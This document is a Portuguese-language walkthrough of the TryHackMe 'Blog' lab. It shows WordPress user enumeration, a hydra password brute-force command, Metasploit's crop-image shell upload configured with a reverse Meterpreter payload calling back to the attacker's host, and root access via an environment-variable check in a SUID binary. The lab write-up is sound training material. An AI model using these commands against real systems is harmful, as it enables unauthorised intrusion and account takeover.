# Blog — TryHackMe

- **Plataforma:** TryHackMe
- **Objetivo:** Obter acesso inicial, escalar privilégios e capturar as flags.
- **Data estimada:** Abril/2024

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap` e encontrei as seguintes portas abertas:

```text
22/tcp   SSH
80/tcp   HTTP
445/tcp  SMB
```

Ao acessar o site na porta `80`, o layout estava quebrado por um erro de redirecionamento de virtual host (o Apache respondia pelo domínio `blog.thm`). Para corrigir, adicionei o IP e o domínio em `/etc/hosts`:

```bash
vim /etc/hosts
```

## 2. Enumeração WordPress

O site era um blog com dois posts: um da mãe do autor (**Karen Wheel**) e outro do criador (**Billy Joel**).

Ao enumerar diretórios, encontrei a página de login:

```text
/wp-login.php
```

Com a extensão **Wappalyzer**, confirmei que o site usava **WordPress**. Em seguida, executei o `wpscan` com um token de API:

```bash
wpscan --url http://blog.thm --api-token <WPSCAN_API_TOKEN_REDACTED>
```

> **Segurança:** o token pessoal da API do WPScan foi removido deste writeup.

A enumeração retornou dois usuários: `bjoel` e `kwheel`.

Salvei ambos em `arquivo.txt` e executei força bruta com o `hydra`:

```bash
hydra -L arquivo.txt -P /usr/share/wordlists/rockyou.txt -v 10.10.169.176 http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In&redirect_to=http%3A%2F%2Fblog.thm%2Fwp-admin%2F&testcookie=1:ERROR"
```

A credencial válida encontrada foi `kwheel` / `cutiepie1`.

## 3. Exploração (WordPress Crop-image Shell Upload)

Pesquisando vulnerabilidades no WordPress `5.0`, encontrei o exploit **WordPress Crop-image Shell Upload**, que permite enviar um arquivo PHP disfarçado de imagem pela função de recorte e obter execução remota de comandos.

No Metasploit, localizei e configurei o módulo:

```text
search crop-image
```

Principais opções configuradas:

```text
PASSWORD   cutiepie1
USERNAME   kwheel
RHOSTS     10.10.223.60
RPORT      80
TARGETURI  /
PAYLOAD    php/meterpreter/reverse_tcp
LHOST      10.6.57.57
LPORT      8080
```

Após obter a sessão Meterpreter, abri uma shell com `shell`.

Ao procurar por `user.txt`, encontrei `/home/bjoel/user.txt`, mas era uma pista falsa:

```text
You won't find what you're looking for here.

TRY HARDER
```

## 4. Escalação de Privilégios

Procurei por arquivos com bit **SUID** habilitado:

```bash
find / -perm -u=s -type f 2>/dev/null
```

<details>
<summary>Explicação do comando</summary>

- `find /`: inicia a busca na raiz.
- `-perm -u=s`: filtra arquivos com o bit SUID ativado.
- `-type f`: considera apenas arquivos regulares.
- `2>/dev/null`: suprime mensagens de erro.

</details>

Entre os resultados, chamou atenção o binário `/usr/sbin/checker`, que não é padrão do Linux (confirmado no [GTFOBins](https://gtfobins.github.io/)).

Executei o `ltrace` para inspecionar as chamadas feitas pelo binário:

```bash
ltrace /usr/sbin/checker
```

Saída:

```text
getenv("admin")                                  = nil
puts("Not an Admin")                             = 13
Not an Admin
+++ exited (status 0) +++
```

O programa verificava apenas se a variável de ambiente `admin` estava definida. Defini a variável e executei o binário novamente:

```bash
export admin=1
/usr/sbin/checker
```

Isso retornou uma shell com privilégios de `root`.

## 5. Captura das Flags

Localizei a verdadeira `user.txt`:

```bash
find / 2>/dev/null | grep user.txt
```

Saída:

```text
/home/bjoel/user.txt
/media/usb/user.txt
```

- **Flag de usuário (`/media/usb/user.txt`):** `<FLAG_REDACTED>`
- **Flag de root (`/root/root.txt`):** `<FLAG_REDACTED>`
